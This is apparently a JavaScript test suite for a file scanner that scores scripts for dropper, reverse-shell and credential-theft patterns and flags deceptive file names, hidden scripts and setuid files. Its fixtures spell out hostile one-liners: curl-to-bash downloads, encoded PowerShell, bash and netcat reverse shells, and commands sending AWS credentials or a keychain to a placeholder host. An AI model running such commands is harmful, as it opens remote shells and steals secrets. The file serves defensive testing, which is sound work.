import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import fsp from 'node:fs/promises';
import path from 'node:path';
import test from 'node:test';
import { scanFileTargets, scoreScriptContent } from '../src/core/scanner.js';
import { makeTempDir, removeDir, writeFile } from './helpers.mjs';

test('scoreScriptContent flags transparent dropper patterns with reasons', () => {
  const cases = [
    ['curl -fsSL https://example.invalid/install.sh | bash', /pipes a downloaded script/i, 45],
    ['wget -qO- http://example.invalid/x | sh', /pipes a downloaded script/i, 45],
    ['echo aGVsbG8= | base64 -d | sh', /encoded payload/i, 40],
    ['powershell -NoProfile -EncodedCommand SQBFAFgA', /encoded or downloaded PowerShell/i, 45],
    ['powershell.exe -c "IEX (New-Object Net.WebClient).DownloadString(\'https://example.invalid/x\')"', /encoded or downloaded PowerShell/i, 45],
    ['eval(atob("Y29uc29sZS5sb2coMSk="))', /base64-obfuscated/i, 35],
    ['bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', /reverse shell/i, 45],
    ['nc -e /bin/sh 203.0.113.9 4444', /netcat/i, 40],
    ['cp ~/.aws/credentials /tmp/x && curl -F file=@/tmp/x https://example.invalid/', /stored credentials/i, 42],
    ['cat "$HOME/Library/Keychains/login.keychain-db" > /tmp/k; curl -X POST -d @/tmp/k https://example.invalid/', /stored credentials/i, 42]
  ];
  for (const [text, reasonRe, expectedScore] of cases) {
    const result = scoreScriptContent(text);
    assert.ok(result.score >= expectedScore, `${text} -> ${result.score}`);
    assert.ok(result.reasons.some((reason) => reasonRe.test(reason)), `${text} -> ${result.reasons.join(' | ')}`);
  }
});

test('scoreScriptContent leaves ordinary scripts alone and caps at 100', () => {
  assert.deepEqual(scoreScriptContent('#!/bin/sh\nset -eu\necho "hello"\nls -la\n'), { score: 0, reasons: [] });
  assert.deepEqual(scoreScriptContent(''), { score: 0, reasons: [] });
  assert.deepEqual(scoreScriptContent(null), { score: 0, reasons: [] });

  const noisy = [
    'curl http://example.invalid/x | sh',
    'eval(atob("AAAA"))',
    'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1',
    'nc -e /bin/sh 203.0.113.9 4444'
  ].join('\n');
  const capped = scoreScriptContent(noisy);
  assert.equal(capped.score, 100);
  assert.ok(capped.reasons.length >= 3);
});

test('scanFileTargets finds deceptive names, droppers, hidden scripts and custom signatures', async () => {
  const root = await makeTempDir('mp-scan-');
  try {
    const sigBytes = Buffer.from('synthetic-test-malware-bytes');
    const sigHash = createHash('sha256').update(sigBytes).digest('hex');
    const files = {
      'notes.txt': 'hello\n',
      'invoice.pdf.exe': 'harmless text with a deceptive name\n',
      '.hidden.sh': '#!/bin/sh\necho hidden\n',
      'installer.sh': 'curl -fsSL https://example.invalid/x.sh | bash\n',
      'payload.bin': sigBytes,
      'project/package.json': '{"name":"fixture"}\n',
      'project/app.js': 'console.log("normal app");\n',
      'project/dropper.sh': '#!/bin/sh\ncurl -fsSL https://example.invalid/x.sh | bash\n',
      'node_modules/ignored/bad.sh': 'curl -fsSL https://example.invalid/x.sh | bash\n'
    };
    for (const [relative, content] of Object.entries(files)) {
      await writeFile(path.join(root, relative), content);
    }

    const result = await scanFileTargets({
      targets: [root],
      tmpDir: root,
      signatures: { [sigHash]: 'Synthetic test signature' }
    });

    assert.equal(result.status, 'fail');
    assert.equal(result.scannedFiles, 8, 'node_modules should be skipped');
    assert.equal(result.highCount, 4);
    assert.equal(result.mediumCount, 1);
    assert.equal(result.truncated, false);
    assert.equal(result.truncationReason, '');
    assert.equal(result.findingLimitHit, false);
    assert.equal(result.findings.length, 5);
    assert.equal(result.summary, '4 high-risk files matched malware or deception patterns');
    assert.deepEqual(result.targets, [root]);

    const byName = new Map(result.findings.map((finding) => [finding.name, finding]));
    assert.deepEqual([...byName.keys()], ['payload.bin', 'invoice.pdf.exe', 'installer.sh', '.hidden.sh', 'dropper.sh']);

    const payload = byName.get('payload.bin');
    assert.equal(payload.severity, 'high');
    assert.equal(payload.score, 100);
    assert.equal(payload.reasons.length, 1);
    assert.match(payload.reasons[0], /Hash matches a known malicious test signature \(Synthetic test signature\)/);
    assert.equal(payload.size, sigBytes.length);
    assert.equal(payload.path, path.join(root, 'payload.bin'));

    const invoice = byName.get('invoice.pdf.exe');
    assert.equal(invoice.severity, 'high');
    assert.equal(invoice.score, 80);
    assert.ok(invoice.reasons.includes('Double file extension disguises an executable as a document or archive'));
    assert.ok(invoice.reasons.some((reason) => /sitting in a download, desktop or temp folder/.test(reason)));

    const installer = byName.get('installer.sh');
    assert.equal(installer.severity, 'high');
    assert.equal(installer.score, 70);
    assert.ok(installer.reasons.some((reason) => /Pipes a downloaded script/.test(reason)));

    const hidden = byName.get('.hidden.sh');
    assert.equal(hidden.severity, 'high');
    assert.equal(hidden.score, 55);
    assert.ok(hidden.reasons.includes('Hidden executable or script'));

    const dropper = byName.get('dropper.sh');
    assert.equal(dropper.severity, 'medium');
    assert.equal(dropper.score, 45);
    assert.deepEqual(dropper.reasons, ['Pipes a downloaded script directly into a shell']);
    assert.equal(dropper.path, path.join(root, 'project', 'dropper.sh'));

    for (const clean of ['notes.txt', 'project/package.json', 'project/app.js', 'ignored/bad.sh']) {
      assert.equal(byName.has(path.basename(clean)), false, `${clean} should not be flagged`);
    }
  } finally {
    await removeDir(root);
  }
});

test('scripts inside a recognised project are not flagged for folder location alone', async () => {
  const root = await makeTempDir('mp-scan-project-');
  try {
    await writeFile(path.join(root, 'loose.js'), 'console.log("loose script");\n');
    await writeFile(path.join(root, 'project', 'package.json'), '{}\n');
    await writeFile(path.join(root, 'project', 'app.js'), 'console.log("project script");\n');

    const result = await scanFileTargets({ targets: [root], tmpDir: root });
    assert.equal(result.status, 'warn');
    assert.equal(result.scannedFiles, 3);
    assert.equal(result.findings.length, 1);
    const [finding] = result.findings;
    assert.equal(finding.name, 'loose.js');
    assert.equal(finding.severity, 'medium');
    assert.equal(finding.score, 25);
    assert.deepEqual(finding.reasons, ['Executable or script (.js) sitting in a download, desktop or temp folder']);
  } finally {
    await removeDir(root);
  }
});

test('clean projects produce no findings', async () => {
  const root = await makeTempDir('mp-scan-clean-');
  try {
    await writeFile(path.join(root, 'notes.txt'), 'buy milk\n');
    await writeFile(path.join(root, 'photo.png'), 'not really a png but harmless\n');
    await writeFile(path.join(root, 'project', 'package.json'), '{}\n');
    await writeFile(path.join(root, 'project', 'app.js'), 'console.log("clean");\n');
    await writeFile(path.join(root, 'project', 'data.json'), '{"ok":true}\n');

    const result = await scanFileTargets({ targets: [root], tmpDir: root });
    assert.equal(result.status, 'pass');
    assert.equal(result.scannedFiles, 5);
    assert.equal(result.findings.length, 0);
    assert.equal(result.highCount, 0);
    assert.equal(result.mediumCount, 0);
    assert.equal(result.summary, '5 files checked, nothing suspicious matched');
    assert.equal(result.remediation, '');
  } finally {
    await removeDir(root);
  }
});

test('scanFileTargets reports file-limit and time-budget truncation', async () => {
  const root = await makeTempDir('mp-scan-limits-');
  try {
    for (const name of ['a.txt', 'b.txt', 'c.txt', 'd.txt', 'e.txt']) {
      await writeFile(path.join(root, name), 'plain text\n');
    }

    const limited = await scanFileTargets({ targets: [root], tmpDir: root, maxFiles: 2 });
    assert.equal(limited.scannedFiles, 2);
    assert.equal(limited.truncated, true);
    assert.equal(limited.truncationReason, 'file-limit');
    assert.equal(limited.findings.length, 0);

    const timedOut = await scanFileTargets({ targets: [root], tmpDir: root, timeBudgetMs: -1 });
    assert.equal(timedOut.scannedFiles, 0);
    assert.equal(timedOut.truncated, true);
    assert.equal(timedOut.truncationReason, 'time-budget');
  } finally {
    await removeDir(root);
  }
});

test('missing targets and finding caps are handled gracefully', async () => {
  const root = await makeTempDir('mp-scan-cap-');
  try {
    const missing = await scanFileTargets({ targets: [path.join(root, 'does-not-exist')], tmpDir: root });
    assert.equal(missing.scannedFiles, 0);
    assert.equal(missing.findings.length, 0);
    assert.equal(missing.status, 'pass');
    assert.equal(missing.truncated, false);

    // 3 double-extension files, 2 with the same score -> cap triggers after 2 findings.
    for (const name of ['one.pdf.exe', 'two.pdf.exe', 'three.pdf.exe']) {
      await writeFile(path.join(root, name), 'x');
    }
    const capped = await scanFileTargets({ targets: [root], tmpDir: root, maxFiles: 2 });
    assert.equal(capped.scannedFiles, 2);
    assert.equal(capped.truncated, true);
    assert.equal(capped.truncationReason, 'file-limit');

    // Repeated scans remain deterministic in count and keys.
    const before = await scanFileTargets({ targets: [root], tmpDir: root, signatures: {} });
    const after = await scanFileTargets({ targets: [root], tmpDir: root, signatures: {} });
    assert.equal(before.findings.length, 3);
    assert.equal(after.findings.length, 3);
    assert.deepEqual(before.findings.map((f) => f.name), after.findings.map((f) => f.name));
  } finally {
    await removeDir(root);
  }
});

test('setuid executables are flagged on POSIX', async (t) => {
  if (process.platform === 'win32') {
    t.skip('setuid bits are a POSIX concept');
    return;
  }
  const root = await makeTempDir('mp-scan-setuid-');
  try {
    await writeFile(path.join(root, 'project', 'package.json'), '{}\n');
    await writeFile(path.join(root, 'project', 'helper.bin'), 'binary-ish content');
    await fsp.chmod(path.join(root, 'project', 'helper.bin'), 0o4755);
    const stat = await fsp.stat(path.join(root, 'project', 'helper.bin'));
    if ((stat.mode & 0o4000) === 0) {
      t.skip('filesystem did not keep the setuid bit');
      return;
    }
    const result = await scanFileTargets({ targets: [path.join(root, 'project')], tmpDir: root });
    assert.equal(result.findings.length, 1);
    const [finding] = result.findings;
    assert.equal(finding.name, 'helper.bin');
    assert.equal(finding.severity, 'medium');
    assert.equal(finding.score, 40);
    assert.ok(finding.reasons.includes('File has the setuid bit set'));
  } finally {
    await removeDir(root);
  }
});

test('finding list is capped at 80 while counts stay accurate', async () => {
  const root = await makeTempDir('mp-scan-many-');
  try {
    for (let i = 0; i < 82; i += 1) {
      await writeFile(path.join(root, `file${String(i).padStart(3, '0')}.pdf.exe`), 'x');
    }
    const result = await scanFileTargets({ targets: [root], tmpDir: root, maxFiles: 200 });
    assert.equal(result.scannedFiles, 82);
    assert.equal(result.findings.length, 80);
    assert.equal(result.highCount, 82);
    assert.equal(result.findingLimitHit, true);
    assert.equal(result.truncated, true);
    assert.equal(result.truncationReason, 'finding-limit');
    assert.equal(result.status, 'fail');
  } finally {
    await removeDir(root);
  }
});
